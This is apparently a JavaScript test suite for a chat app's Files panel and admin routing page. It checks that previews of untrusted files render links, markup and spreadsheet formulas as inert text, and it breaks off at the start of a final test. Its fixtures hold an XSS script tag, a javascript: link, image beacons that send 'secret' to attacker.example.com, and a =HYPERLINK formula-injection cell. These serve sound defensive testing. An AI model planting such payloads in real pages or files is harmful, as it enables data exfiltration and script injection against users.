/* The Files panel (views/files.js) and the admin routing page (views/admin.js) against the stand-in DOM and
   a fake server. Nothing here opens a socket or starts a timer. */

import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import path from "node:path";
import test from "node:test";
import { catalogue } from "./catalogue.mjs";
import { load } from "./common.mjs";
import { byClass, byTag, fakeFetch, install, settle, shownText } from "./fakedom.mjs";

const document = install();
const api = await load("api.js");
const files = await load("views/files.js");
const admin = await load("views/admin.js");
const { createFilesPanel, previewNode, parseDelimited, downloadWords, FILE_PREVIEW_CHARS, CSV_ROWS, CSV_COLS } = files;

const CID = "c_00000000000000c1";
const REPORT = "f_00000000000000a1";
const LOG = "f_00000000000000a2";
const GONE = "f_00000000000000a3";

const fileOf = (over = {}) => ({
  id: REPORT, conversation_id: CID, origin: "artifact", name: "report.md", kind: "markdown", classes: ["external"], version: 2,
  bytes: 4810, chars: 4790, lines: 96, state: "live", meta: { hidden_chars: 0, defanged: 3, title: "Weekly report" }, created: 1797976800, updated: 1797976900,
  ...over,
});
const versionsOf = (file, extra = {}) => Array.from({ length: file.version }, (_, i) => ({
  version: i + 1, bytes: file.bytes, chars: file.chars, lines: file.lines, classes: file.classes, run_id: null, turn_id: null,
  created: 1797976800 + i, has_content: true, ...(extra[i + 1] || {}),
}));

/* a fake file store: the list, one detail per file, and whatever a test adds */
function server({ list = [fileOf()], text = {}, versions = {}, overrides = {} } = {}) {
  const log = [];
  const store = { list };
  const routes = {
    ["GET /api/v1/conversations/" + CID + "/files"]: () => ({ files: store.list, usage: { bytes: 6120, max_bytes: 20000000, count: store.list.filter((f) => f.state === "live").length, max_count: 50 } }),
    ...overrides,
  };
  for (const f of list) {
    routes["GET /api/v1/files/" + f.id] ??= (_b, url) => {
      const now = store.list.find((x) => x.id === f.id) || f;
      const body = typeof text[f.id] === "function" ? text[f.id](url.searchParams.get("version")) : text[f.id] ?? "";
      return { ...now, versions: versionsOf(now, versions[f.id]), preview: typeof body === "string" ? { text: body, truncated: false } : body };
    };
  }
  globalThis.fetch = fakeFetch(routes, log);
  return { log, routes, store, calls: (method, at) => log.filter((c) => c.method === method && (at instanceof RegExp ? at.test(c.path) : c.path === at)) };
}

const buttons = (node, label) => byTag(node, "button").filter((b) => b.textContent === label);
const anchors = (node) => byTag(node, "a");
const pick = (panel, name) => buttons(panel.node, name)[0];

async function opened(srv, { name = "report.md", ...options } = {}) {
  const panel = createFilesPanel({ api, conversationId: CID, ...options });
  await settle();
  if (name) { pick(panel, name).click(); await settle(); }
  return panel;
}

/* ---------- the list ---------- */

test("files panel: the conversation's files newest first, a deleted one as text, and the usage", async () => {
  const srv = server({ list: [
    fileOf(),
    fileOf({ id: LOG, origin: "upload", name: "access.log", kind: "log", classes: ["confidential"], version: 1, bytes: 1310, lines: 18220, meta: { hidden_chars: 37, defanged: 0, title: null } }),
    fileOf({ id: GONE, origin: "upload", name: "old-notes.txt", kind: "text", classes: [], version: 1, state: "deleted" }),
  ] });
  const panel = await opened(srv, { name: null });
  assert.equal(srv.calls("GET", "/api/v1/conversations/" + CID + "/files").length, 1, "the panel reads the list when it is made");
  const items = byClass(panel.node, "files-item");
  assert.deepEqual(items.map((li) => li.textContent.replace(/\s+/g, " ").slice(0, 13)), ["report.mdwrit", "access.loguploa".slice(0, 13), "old-notes.txt"]);
  const said = shownText(panel.node);
  assert.match(said, /2 of 50 files · 6\.1 kB of 20\.0 MB/);
  assert.match(said, /written by a run · v2 · 4\.8 kB · 96 lines/);
  assert.match(said, /uploaded · v1 · 1\.3 kB · 18,220 lines/);
  assert.match(said, /local-only/, "the class confidential in words");
  assert.match(said, /old-notes\.txt \(deleted\)/);
  assert.equal(buttons(panel.node, "old-notes.txt").length, 0, "a deleted file cannot be opened");
  assert.equal(anchors(panel.node).length, 0, "nothing is offered for download before a file is opened");
  assert.equal(byClass(panel.node, "file-preview").length, 0);

  pick(panel, "access.log").click();
  await settle();
  assert.match(shownText(panel.node), /37 invisible characters removed/);
  assert.equal(pick(panel, "access.log").getAttribute("aria-expanded"), "true");
  assert.equal(pick(panel, "report.md").getAttribute("aria-expanded"), "false");

  pick(panel, "access.log").click();    // the open file's name closes it
  await settle();
  assert.equal(byClass(panel.node, "file-preview").length, 0);
  assert.equal(pick(panel, "access.log").getAttribute("aria-expanded"), "false");
});

test("files panel: without a conversation nothing is asked, and an unreadable list is said", async () => {
  const srv = server();
  const none = createFilesPanel({ api, conversationId: null });
  await none.refresh();
  assert.equal(srv.log.length, 0);
  assert.match(shownText(none.node), /No files yet/);
  assert.throws(() => createFilesPanel({ conversationId: CID }), /api client/);

  srv.routes["GET /api/v1/conversations/" + CID + "/files"] = () => ({ status: 409, body: { error: { code: "files_disabled", message: "files are switched off on this deployment" } } });
  const panel = createFilesPanel({ api, conversationId: () => CID });
  await settle();
  assert.match(shownText(panel.node), /files are switched off on this deployment/);
  assert.match(byClass(panel.node, "files-status")[0].getAttribute("class"), /\berr\b/);
});

/* ---------- previews ---------- */

const HOSTILE_MD = [
  "# Findings <script>alert(1)</script>",
  "",
  "See [the release notes](https://example.com/llama.cpp/releases) and https://example.com/bare.",
  "![beacon](https://attacker.example.com/p?d=secret)",
  '<img src="//attacker.example.com/p?d=secret"> <a href="https://attacker.example.com/">click</a>',
  "[run](javascript" + ":alert(1))",
].join("\n");

test("artifact preview of a classed file renders no anchor", async () => {
  const srv = server({ text: { [REPORT]: HOSTILE_MD } });
  const panel = await opened(srv);
  const preview = byClass(panel.node, "file-preview")[0];
  assert.ok(preview, "the preview is drawn");
  assert.equal(anchors(preview).length, 0, "a file with any class has no live link");
  for (const tag of ["img", "script", "iframe", "a", "link", "object", "embed"]) assert.equal(byTag(preview, tag).length, 0, tag);
  const said = shownText(preview);
  assert.match(said, /the release notes \(https:\/\/example\.com\/llama\.cpp\/releases\)/, "the label and the address, as text");
  assert.match(said, /<script>alert\(1\)<\/script>/, "markup is text");
  assert.match(said, /!\[beacon\]/, "image syntax stays text");
  assert.match(said, /<img src="\/\/attacker\.example\.com/);
  assert.match(shownText(panel.node), /Links in this preview are shown as text: the file holds text somebody else wrote\./);
  // the only anchors of the panel are the two download controls, whose address holds the id and nothing of the content
  assert.deepEqual(anchors(panel.node).map((a) => a.href), [
    "/api/v1/files/" + REPORT + "/content?version=2&raw=0", "/api/v1/files/" + REPORT + "/content?version=2&raw=1"]);

  // a class of the shown version counts even when the file object's own list is empty
  const stale = server({ list: [fileOf({ classes: [] })], text: { [REPORT]: HOSTILE_MD }, versions: { [REPORT]: { 2: { classes: ["hostile"] } } } });
  const second = await opened(stale);
  assert.equal(anchors(byClass(second.node, "file-preview")[0]).length, 0);
  assert.match(shownText(second.node), /text that may be written by attackers/);
});

test("files panel: an unclassed file has links with their host, until the conversation is tainted", async () => {
  const clean = fileOf({ classes: [], meta: { hidden_chars: 0, defanged: 0, title: null } });
  let tainted = false;
  const srv = server({ list: [clean], text: { [REPORT]: HOSTILE_MD } });
  const panel = await opened(srv, { tainted: () => tainted });
  let preview = byClass(panel.node, "file-preview")[0];
  // md.js makes anchors of https addresses only, the bare one inside the written-out <a> tag included; the tag itself is text
  assert.deepEqual(anchors(preview).map((a) => a.href), ["https://example.com/llama.cpp/releases", "https://example.com/bare", "https://attacker.example.com/"]);
  assert.match(shownText(preview), /<a href="/);
  assert.match(shownText(preview), /\(example\.com\)/, "the host is written after the link");
  assert.equal(byTag(preview, "img").length, 0);
  assert.doesNotMatch(shownText(panel.node), /Links in this preview are shown as text/);

  tainted = true;                       // a run on the page now holds tool data
  await panel.refresh();
  preview = byClass(panel.node, "file-preview")[0];
  assert.equal(anchors(preview).length, 0);
  assert.match(shownText(panel.node), /Links in this preview are shown as text: this conversation holds tool data\./);

  // the same as a plain value
  const fixed = await opened(server({ list: [clean], text: { [REPORT]: HOSTILE_MD } }), { tainted: true });
  assert.equal(anchors(byClass(fixed.node, "file-preview")[0]).length, 0);
});

test("the preview clips", async () => {
  const long = "x".repeat(FILE_PREVIEW_CHARS + 10000);
  assert.equal(FILE_PREVIEW_CHARS, 50000);
  const node = previewNode(fileOf({ kind: "text", name: "notes.txt" }), { text: long, truncated: false });
  assert.equal(byTag(node, "pre")[0].textContent.length, FILE_PREVIEW_CHARS, "never more than the cap, whatever the server sent");
  assert.match(shownText(node), /The preview stops at 50,000 characters: download for the rest\./);

  const srv = server({ list: [fileOf({ origin: "upload", name: "access.log", kind: "log", classes: ["external"] })], text: { [REPORT]: { text: "line 1\nline 2", truncated: true } } });
  const panel = await opened(srv, { name: "access.log" });
  assert.equal(byTag(byClass(panel.node, "file-preview")[0], "pre")[0].textContent, "line 1\nline 2", "a log is preformatted text");
  assert.match(shownText(panel.node), /download for the rest/, "the server's own truncated flag says the same");

  const short = previewNode(fileOf({ kind: "text" }), { text: "all of it", truncated: false });
  assert.doesNotMatch(shownText(short), /download for the rest/);
  assert.equal(byTag(previewNode(fileOf({ kind: "text" }), null), "pre")[0].textContent, "", "no preview at all is an empty one");
});

test("files panel: JSON is indented, CSV is a table of text cells with at most 200 rows and 30 columns", () => {
  const json = previewNode(fileOf({ kind: "json", name: "data.json" }), { text: '{"a":[1,2],"b":"<b>x</b>"}', truncated: false });
  assert.equal(byTag(json, "pre")[0].textContent, '{\n  "a": [\n    1,\n    2\n  ],\n  "b": "<b>x</b>"\n}');
  assert.equal(byTag(json, "b").length, 0);
  const cut = previewNode(fileOf({ kind: "json" }), { text: '{"a":[1,2', truncated: true });
  assert.equal(byTag(cut, "pre")[0].textContent, '{"a":[1,2', "text that does not parse is shown as it is");

  const header = Array.from({ length: 40 }, (_, i) => "c" + i).join(",");
  const rows = Array.from({ length: 300 }, (_, i) => Array.from({ length: 40 }, (_, j) => (i === 0 && j === 0 ? '=HYPERLINK("https://attacker.example.com/","x")'.replace(/"/g, '""').replace(/^/, '"').replace(/$/, '"') : "1")).join(","));
  const csv = previewNode(fileOf({ kind: "csv", name: "table.csv" }), { text: [header, ...rows].join("\r\n"), truncated: false });
  assert.equal(byTag(csv, "th").length, CSV_COLS);
  assert.equal(byTag(csv, "tr").length, CSV_ROWS, "the header and 199 rows");
  assert.equal(byTag(byTag(csv, "tr")[1], "td").length, CSV_COLS);
  assert.equal(byTag(csv, "td")[0].textContent, '=HYPERLINK("https://attacker.example.com/","x")', "a formula is letters in a cell");
  assert.equal(byTag(csv, "a").length, 0);
  assert.match(shownText(csv), /Shown: the first 200 of 301 rows, the first 30 of 40 columns\./);

  const tsv = previewNode(fileOf({ kind: "csv", name: "table.tsv" }), { text: "name\tsize\na,b\t3\n", truncated: false });
  assert.deepEqual(byTag(tsv, "th").map((c) => c.textContent), ["name", "size"]);
  assert.deepEqual(byTag(tsv, "td").map((c) => c.textContent), ["a,b", "3"]);
  assert.doesNotMatch(shownText(tsv), /Shown:/);

  for (const kind of ["text", "code", "log", "something-new", undefined]) {
    const node = previewNode(fileOf({ kind }), { text: "[x](https://example.com/)\n<b>bold</b>", truncated: false });
    assert.equal(byTag(node, "pre")[0].textContent, "[x](https://example.com/)\n<b>bold</b>", String(kind));
    assert.equal(byTag(node, "a").length + byTag(node, "b").length, 0);
  }
});

test("files: parseDelimited reads quotes, doubled quotes, CRLF and keeps only what it is asked to", () => {
  assert.deepEqual(parseDelimited('a,b\n"x, y","say ""hi"""\n').rows, [["a", "b"], ["x, y", 'say "hi"']]);
  assert.deepEqual(parseDelimited('a,"line\nbreak"\r\nc,d').rows, [["a", "line\nbreak"], ["c", "d"]]);
  assert.deepEqual(parseDelimited("a,,c\n\n,\n").rows, [["a", "", "c"], ["", ""]], "an empty line is not a record");
  assert.deepEqual(parseDelimited("1\n2\n3\n4", ",", 2), { rows: [["1"], ["2"]], total: 4 });
  assert.deepEqual(parseDelimited("", ","), { rows: [], total: 0 });
  assert.deepEqual(parseDelimited(null, ","), { rows: [], total: 0 });
});

/* ---------- downloads ---------- */

test("files panel: Download and Download raw for the shown version, and what differs between them", async () => {
  const srv = server({ text: { [REPORT]: (v) => "text of version " + (v ?? "current") }, versions: { [REPORT]: { 1: { has_content: true } } } });
  const panel = await opened(srv);
  let links = anchors(panel.node);
  assert.deepEqual(links.map((a) => a.textContent), ["Download", "Download raw"]);
  assert.deepEqual(links.map((a) => a.href), ["/api/v1/files/" + REPORT + "/content?version=2&raw=0", "/api/v1/files/" + REPORT + "/content?version=2&raw=1"]);
  for (const a of links) assert.equal(a.getAttribute("target"), null);
  assert.match(shownText(panel.node), /Download raw leaves that line out; nothing else differs\./);
  assert.match(shownText(panel.node), /3 addresses made inert/);
  assert.match(shownText(panel.node), /Title: Weekly report/);
  assert.match(shownText(panel.node), /report\.md v2\. Written by a model\. It read: third-party content\. Not reviewed by a person\./);

  const picker = byTag(panel.node, "select")[0];
  assert.deepEqual(byTag(picker, "option").map((o) => o.textContent), ["v2 (current)", "v1"]);
  picker.value = "1";
  picker.dispatch("change");
  await settle();
  assert.deepEqual(srv.calls("GET", "/api/v1/files/" + REPORT).map((c) => c.query), [{}, { version: "1" }]);
  links = anchors(panel.node);
  assert.deepEqual(links.map((a) => a.href), ["/api/v1/files/" + REPORT + "/content?version=1&raw=0", "/api/v1/files/" + REPORT + "/content?version=1&raw=1"]);
  assert.match(shownText(byClass(panel.node, "file-preview")[0]), /text of version 1/);
  assert.equal(byTag(panel.node, "select")[0].value, "1", "the picker stays on the version shown");
});

test("files panel: a version without content has no download, and a file with a strange id none either", async () => {
  const srv = server({ versions: { [REPORT]: { 1: { has_content: false } } }, text: { [REPORT]: "current text" } });
  const panel = await opened(srv);
  const picker = byTag(panel.node, "select")[0];
  assert.deepEqual(byTag(picker, "option").map((o) => o.textContent), ["v2 (current)", "v1 (content no longer kept)"]);
  picker.value = "1";
  picker.dispatch("change");
  await settle();
  assert.equal(anchors(panel.node).length, 0);
  assert.match(shownText(panel.node), /The content of this version is no longer kept\./);
  assert.equal(byClass(panel.node, "file-preview").length, 0);

  const odd = "f_00000000000000a1/../../admin";
  const bad = fileOf({ id: odd, name: "odd.md" });
  const routes = {
    ["GET /api/v1/conversations/" + CID + "/files"]: () => ({ files: [bad], usage: null }),
    "GET /api/v1/admin": () => ({ ...bad, versions: versionsOf(bad), preview: { text: "x", truncated: false } }),
  };
  const log = [];
  globalThis.fetch = fakeFetch(routes, log);
  const second = createFilesPanel({ api, conversationId: CID });
  await settle();
  pick(second, "odd.md").click();
  await settle();
  assert.equal(log[1].path, "/api/v1/files/" + encodeURIComponent(odd), "an id is one path segment, whatever it holds");
  assert.equal(anchors(second.node).length, 0);
});

test("files: the words for the two downloads follow the table of 7.7", () => {
  const words = (over, classes = over.classes ?? []) => downloadWords(fileOf(over), classes);
  assert.match(words({ origin: "artifact", kind: "markdown" }), /Download raw leaves that line out/);
  assert.match(words({ origin: "artifact", kind: "text" }), /Download raw leaves that line out/);
  assert.match(words({ origin: "artifact", kind: "json", classes: ["hostile"] }), /Both give the same file, so it still parses/);
  assert.match(words({ origin: "artifact", kind: "csv", classes: ["confidential"] }), /Both give the same file.*prefixed with an apostrophe in both/);
  assert.doesNotMatch(words({ origin: "artifact", kind: "csv", classes: [] }), /apostrophe/);
  assert.match(words({ origin: "upload", kind: "csv", classes: ["external"] }), /Download raw is the stored text without that change/);
  assert.equal(words({ origin: "upload", kind: "csv", classes: [] }), "Both give the stored text.");
  assert.equal(words({ origin: "upload", kind: "log", classes: ["hostile"] }), "Both give the stored text.");
});

test("files panel: the server's own provenance words are shown when the file carries them", async () => {
  const line = "report.md v2. Written by model coder (worker, task logs). It read: attacker-written, third-party. Not reviewed by a person.";
  const srv = server({ list: [fileOf({ classes: ["external", "hostile"], meta: { hidden_chars: 0, defanged: 0, title: "<b>t</b>", provenance: line } })] });
  const panel = await opened(srv);
  assert.equal(byClass(panel.node, "file-provenance")[0].textContent, line);
  assert.match(shownText(panel.node), /Title: <b>t<\/b>/);
  assert.equal(byTag(panel.node, "b").length, 0, "a title is text");

  const upload = await opened(server({ list: [fileOf({ origin: "upload", name: "notes.md" })] }), { name: "notes.md" });
  assert.equal(byClass(upload.node, "file-provenance").length, 0, "an upload has no provenance line");
});

/* ---------- the class control and delete ---------- */

test("files panel: a class is added, never removed, and a refusal is said in the server's words", async () => {
  const srv = server({ overrides: {
    ["PATCH /api/v1/files/" + REPORT]: (body) => { srv.store.list = [fileOf({ classes: ["confidential", "external"] })]; return srv.store.list[0]; },
  } });
  const panel = await opened(srv);
  const choice = () => byTag(panel.node, "select")[1];
  assert.deepEqual(byTag(choice(), "option").map((o) => o.getAttribute("value")), ["confidential", "hostile"]);
  assert.match(byTag(choice(), "option")[0].textContent, /local models only/);
  assert.match(byTag(choice(), "option")[1].textContent, /written by an attacker/);
  assert.equal(buttons(panel.node, "Remove class").length, 0);

  buttons(panel.node, "Add class")[0].click();
  await settle();
  assert.deepEqual(srv.calls("PATCH", "/api/v1/files/" + REPORT).map((c) => c.body), [{ class: "confidential" }]);
  assert.equal(srv.calls("PATCH", "/api/v1/files/" + REPORT)[0].headers["Content-Type"], "application/json");
  assert.match(shownText(panel.node), /Added confidential to report\.md\. A class is never removed\./);
  assert.equal(srv.calls("GET", "/api/v1/conversations/" + CID + "/files").length, 2, "the list is read again after a change");
  assert.deepEqual(byTag(choice(), "option").map((o) => o.getAttribute("value")), ["hostile"], "what the file already has is not offered");
  assert.match(shownText(byClass(panel.node, "file-head")[0]), /local-only/);

  srv.routes["PATCH /api/v1/files/" + REPORT] = () => ({ status: 409, body: { error: { code: "turn_running", message: "a turn is running in this conversation" } } });
  buttons(panel.node, "Add class")[0].click();
  await settle();
  assert.match(shownText(panel.node), /a turn is running in this conversation/);
  assert.match(byClass(panel.node, "files-status")[0].getAttribute("class"), /\berr\b/);

  srv.store.list = [fileOf({ classes: ["confidential", "external", "hostile"] })];
  await panel.refresh();
  assert.equal(choice().disabled, true);
  assert.equal(buttons(panel.node, "Add class")[0].disabled, true, "nothing left to add");
});

test("files panel: delete asks once more, then the file is listed as deleted", async () => {
  const srv = server({ overrides: {
    ["DELETE /api/v1/files/" + REPORT]: () => { srv.store.list = [fileOf({ state: "deleted" })]; return { status: 204, body: null }; },
  } });
  const panel = await opened(srv);
  buttons(panel.node, "Delete")[0].click();
  await settle();
  assert.equal(srv.calls("DELETE", "/api/v1/files/" + REPORT).length, 0, "the first press only asks");
  buttons(panel.node, "Really delete this file?")[0].click();
  await settle();
  assert.equal(srv.calls("DELETE", "/api/v1/files/" + REPORT).length, 1);
  assert.match(shownText(panel.node), /Deleted report\.md\./);
  assert.match(shownText(panel.node), /report\.md \(deleted\)/);
  assert.equal(byClass(panel.node, "file-preview").length, 0);
  assert.equal(anchors(panel.node).length, 0);
});

test("files panel: while a turn runs the class control and delete are disabled with the reason, the downloads are not", async () => {
  let running = true;
  const srv = server({ text: { [REPORT]: "the text" } });
  const panel = await opened(srv, { running: () => running });
  assert.match(shownText(panel.node), /A turn is running: a class can be added and a file deleted when this turn has ended\./);
  const add = buttons(panel.node, "Add class")[0];
  const remove = buttons(panel.node, "Delete")[0];
  assert.equal(add.disabled, true);
  assert.equal(remove.disabled, true);
  assert.equal(byTag(panel.node, "select")[1].disabled, true);
  assert.equal(byTag(panel.node, "select")[0].disabled, false, "the version picker reads only");
  add.click(); remove.click();
  await settle();
  assert.equal(srv.log.filter((c) => c.method !== "GET").length, 0, "nothing is sent");
  assert.equal(anchors(panel.node).length, 2, "Download and Download raw stay");
  assert.ok(byClass(panel.node, "file-preview")[0]);

  running = false;                      // the turn ended: chat.js calls refresh()
  await panel.refresh();
  assert.doesNotMatch(shownText(panel.node), /A turn is running/);
  assert.equal(buttons(panel.node, "Add class")[0].disabled, false);
  assert.equal(buttons(panel.node, "Delete")[0].disabled, false);

  const fixed = await opened(server(), { running: true });
  assert.equal(buttons(fixed.node, "Delete")[0].disabled, true, "the same as a plain value");
});

test("files panel: show() opens one file, as an artifact card's Open does", async () => {
  const srv = server({ list: [fileOf(), fileOf({ id: LOG, origin: "upload", name: "access.log", kind: "log", version: 1 })], text: { [LOG]: "GET /" } });
  const panel = createFilesPanel({ api, conversationId: CID });
  await panel.show(LOG);
  assert.equal(pick(panel, "access.log").getAttribute("aria-expanded"), "true");
  assert.equal(byTag(byClass(panel.node, "file-preview")[0], "pre")[0].textContent, "GET /");
  await panel.show(LOG);
  assert.equal(pick(panel, "access.log").getAttribute("aria-expanded"), "true", "showing the open file again keeps it open");
});

test("files.js sets no address and builds no URL itself", () => {
  const source = readFileSync(path.join(process.env.HARNESS_JS, "views", "files.js"), "utf8");
  assert.doesNotMatch(source, /\.href\b/);
  assert.doesNotMatch(source, /\/content\?/);
  assert.doesNotMatch(source, /blob:|data:|createObjectURL|new URL\(/);
  assert.doesNotMatch(source, /\bimport\s*\(/, "it opens no other view");
  assert.match(source, /import \{[^}]*\bdownload\b[^}]*\} from "\.\.\/dom\.js";/);
});

/* ---------- admin: routing ---------- */

const health = (over = {}) => ({ state: "up", failures: 0, retry_in_s: null, last_error: null, hold: null, held_until: null, transitions: { up: 0, down: 0, probing: 0 }, ...over });
const ROUTING = () => ({
  index: { version: 2, warnings: ["the gateway lists coder-xl, which the index does not name"] },
  models: [
    { id: "coder", route: "local", capabilities: ["tools", "reasoning", "local"], slots: 1, intermittent: false, available: true, reason: null,
      health: health(), queue: { in_flight: 1, queued: 3, oldest_wait_ms: 42000, runs: 4 } },
    { id: "coder-fast", route: "local", capabilities: ["tools", "local"], slots: 1, intermittent: true, available: false, reason: "down",
      health: health({ state: "down", failures: 1, retry_in_s: 20.4, last_error: "first_byte_timeout", transitions: { up: 0, down: 2, probing: 1 } }),
      queue: { in_flight: 0, queued: 0, oldest_wait_ms: 0, runs: 0 } },
  ],
  tasks: [
    { type: "research", needs: ["tools"], spread: true, models: ["coder-fast", "coder"], effective: "coder",
      selection: { policy: "spread", index_version: 2, requested: "coder-fast", chosen: "coder", reason: "fallback_down", needs: ["tools"],
                   candidates: [{ model: "coder-fast", verdict: "skipped", why: "breaker_open" }, { model: "coder", verdict: "chosen", why: "ok" }] } },
    { type: "security", needs: [], spread: false, models: ["coder"], effective: "coder",
      selection: { policy: "chain", index_version: 2, requested: "coder", chosen: "coder", reason: "first_choice", needs: [], candidates: [{ model: "coder", verdict: "chosen", why: "ok" }] } },
    { type: "vision", needs: ["vision"], spread: false, models: ["coder-fast"], effective: null,
      selection: { policy: "chain", index_version: 2, requested: "coder-fast", chosen: null, reason: "none", needs: ["vision"], candidates: [{ model: "coder-fast", verdict: "skipped", why: "missing_capability" }] } },
  ],
  gateway: { in_flight: 1, limit: 6, prices_age_s: 41.7, unreachable: false },
});

function routingHost(state = ROUTING(), { isAdmin = true } = {}) {
  const log = [];
  const host = { state, log, alive: true, timers: [], stopped: 0, refreshed: 0, hold: null };
  host.routes = {
    "GET /api/v1/admin/routing": () => host.state,
    "POST /api/v1/admin/routing/hold": (body) => {
      if (host.hold) return host.hold(body);
      const model = host.state.models.find((m) => m.id === body.model);
      model.health = health({ ...model.health, hold: body.hold === "off" ? null : body.hold, state: body.hold === "off" ? "up" : "down", held_until: body.hold === "down" ? 1797976800 + 43200 : null });
      return model;
    },
  };
  globalThis.fetch = fakeFetch(host.routes, log);
  host.ctx = {
    alive: () => host.alive, isAdmin, catalogue, refreshCatalogue() { host.refreshed++; },
    every(ms, fn) { host.timers.push({ ms, fn }); return () => { host.stopped++; }; },
  };
  host.gets = () => log.filter((c) => c.method === "GET" && c.path === "/api/v1/admin/routing").length;
  host.posts = () => log.filter((c) => c.method === "POST").map((c) => c.body);
  return host;
}
const rowOf = (root, id) => byTag(root, "tr").find((tr) => tr.getAttribute("data-model") === id);

test("admin routing: a state word, slots in use, runs, queue and retry time per model; chain, spread, effective model and dry run per task; the warnings", async () => {
  const host = routingHost();
  const root = document.createElement("main");
  await admin.render(root, "routing", host.ctx);
  const tabs = byClass(root, "tab");
  assert.equal(tabs[tabs.length - 1].href, "#/admin/routing");
  assert.equal(tabs[tabs.length - 1].textContent, "Routing");
  assert.equal(tabs[tabs.length - 1].getAttribute("aria-selected"), "true");
  assert.deepEqual(tabs.slice(0, 5).map((t) => t.href), ["#/admin/connections", "#/admin/search", "#/admin/models", "#/admin/limits", "#/admin/audit"]);

  const coder = shownText(rowOf(root, "coder"));
  assert.match(coder, /coder/);
  assert.match(coder, /local · tools, reasoning, local/);
  assert.match(coder, /up/);
  assert.match(coder, /1 of 1/, "slots in use");
  assert.match(coder, /3 · oldest waits 42\.0 s/, "the queue and its oldest wait");
  assert.match(coder, /closed/);
  assert.match(coder, /Not held\./);
  assert.equal(byTag(rowOf(root, "coder"), "td")[3].textContent, "4", "runs");

  const fast = shownText(rowOf(root, "coder-fast"));
  assert.match(fast, /intermittent/);
  assert.match(fast, /down/);
  assert.match(fast, /1 failure in a row · last: first_byte_timeout · tried again in 21 s · went down 2 times/);
  assert.match(byClass(rowOf(root, "coder-fast"), "chip")[0].getAttribute("class"), /chip-bad/);
  assert.match(byClass(rowOf(root, "coder"), "chip")[0].getAttribute("class"), /chip-ok/);

  for (const row of [rowOf(root, "coder"), rowOf(root, "coder-fast")]) {
    assert.deepEqual(byTag(row, "button").map((b) => b.textContent), ["Off until I switch it back on", "Off, but try it every 5 minutes", "Release"]);
    assert.equal(byTag(row, "button")[2].disabled, true, "nothing to release");
  }

  const said = shownText(root);
  assert.match(said, /Gateway: 1 of 6 calls in flight · prices read 42 s ago/);
  assert.doesNotMatch(said, /NOT REACHABLE/);
  assert.match(said, /research[\s\S]*coder-fast \u2192 coder[\s\S]*over the chain[\s\S]*tools/);
  assert.match(said, /coder-fast is not answering; coder-fast: passed over \(is not answering\); coder: chosen/);
  assert.match(said, /the first choice for this task; coder: chosen/);
  assert.match(said, /no model/);
  assert.match(said, /no model is available; coder-fast: passed over \(lacks a capability this task needs\)/);
  assert.match(said, /Model index version 2\./);
  assert.match(said, /the gateway lists coder-xl, which the index does not name/);
});

test("admin routing: the hold switch sends each kind and Release, reads the list again, and says a refusal", async () => {
  const host = routingHost();
  const root = document.createElement("main");
  await admin.render(root, "routing", host.ctx);
  const press = async (id, label) => { byTag(rowOf(root, id), "button").find((b) => b.textContent === label).click(); await settle(); };

  await press("coder-fast", "Off, but try it every 5 minutes");
  assert.deepEqual(host.posts(), [{ model: "coder-fast", hold: "probe" }]);
  assert.equal(host.gets(), 2, "read again after the change");
  assert.equal(host.refreshed, 1, "the catalogue, and with it every user's header pill, is refreshed");
  let fast = shownText(rowOf(root, "coder-fast"));
  assert.match(fast, /held by an admin/);
  assert.match(fast, /Held: Off, but try it every 5 minutes\./);
  assert.match(shownText(root), /coder-fast is held: Off, but try it every 5 minutes\./);
  let held = byTag(rowOf(root, "coder-fast"), "button");
  assert.deepEqual(held.map((b) => b.disabled), [false, true, false], "the kind that is set is not offered again; Release is");

  await press("coder-fast", "Off until I switch it back on");
  assert.deepEqual(host.posts()[1], { model: "coder-fast", hold: "down" });
  fast = shownText(rowOf(root, "coder-fast"));
  assert.match(fast, /Held: Off until I switch it back on \(until \d\d-\d\d \d\d:\d\d:\d\d UTC\)\./);

  await press("coder-fast", "Release");
  assert.deepEqual(host.posts()[2], { model: "coder-fast", hold: "off" });
  assert.match(shownText(rowOf(root, "coder-fast")), /Not held\./);
  assert.match(shownText(root), /coder-fast is released/);
  assert.equal(byTag(rowOf(root, "coder-fast"), "button")[2].disabled, true);

  host.hold = () => ({ status: 400, body: { error: { code: "bad_request", message: "the index lists no such model" } } });
  await press("coder", "Off until I switch it back on");
  assert.match(shownText(root), /the index lists no such model/);
  assert.match(byClass(root, "status-bar")[0].getAttribute("class"), /\berr\b/);
  assert.match(shownText(rowOf(root, "coder")), /Not held\./);
  assert.equal(host.refreshed, 3, "a refused hold changes nothing to announce");
});

test("admin routing: read again every 5 seconds while open, rows updated in place, and never after the page was left", async () => {
  const host = routingHost();
  const root = document.createElement("main");
  await admin.render(root, "routing", host.ctx);
  assert.equal(admin.ROUTING_POLL_MS, 5000);
  assert.deepEqual(host.timers.map((t) => t.ms), [5000]);
  assert.equal(host.gets(), 1);
  const tick = async () => { host.timers[0].fn(); await settle(); };
  const row = rowOf(root, "coder-fast");
  const button = byTag(row, "button")[0];

  host.state = ROUTING();
  host.state.models[1].health = health({ state: "probing", failures: 1, retry_in_s: null, last_error: "first_byte_timeout" });
  host.state.models[0].queue = { in_flight: 0, queued: 0, oldest_wait_ms: 0, runs: 0 };
  host.state.gateway.unreachable = true;
  await tick();
  assert.equal(host.gets(), 2);
  assert.equal(rowOf(root, "coder-fast"), row, "the row is the same node");
  assert.equal(byTag(row, "button")[0], button, "and so is the button an admin may be about to press");
  assert.match(shownText(row), /being tried again/);
  assert.match(byClass(row, "chip")[0].getAttribute("class"), /chip-warn/);
  assert.match(shownText(rowOf(root, "coder")), /0 of 1/);
  assert.match(shownText(root), /NOT REACHABLE/);

  host.state = { ...ROUTING(), models: [ROUTING().models[0]] };      // the index was reloaded without the second model
  await tick();
  assert.equal(rowOf(root, "coder-fast"), undefined);
  assert.ok(rowOf(root, "coder"));

  document.hidden = true;               // nobody is looking
  await tick();
  assert.equal(host.gets(), 3);
  document.hidden = false;

  host.routes["GET /api/v1/admin/routing"] = () => ({ status: 503, body: { error: { code: "internal", message: "the engine is restarting." } } });
  await tick();
  assert.match(shownText(root), /Not read again: the engine is restarting\. What is shown may be out of date\./);
  assert.ok(rowOf(root, "coder"), "the last picture stays");
  host.routes["GET /api/v1/admin/routing"] = () => host.state;
  await tick();
  assert.doesNotMatch(shownText(root), /Not read again/);

  const before = host.gets();
  host.alive = false;                   // another page is shown
  await tick();
  assert.equal(host.gets(), before, "no request for a page that is gone");
  assert.equal(host.stopped, 1, "and the timer is stopped");
});

test("admin routing: closed to everyone else, and an engine without routing is said", async () => {
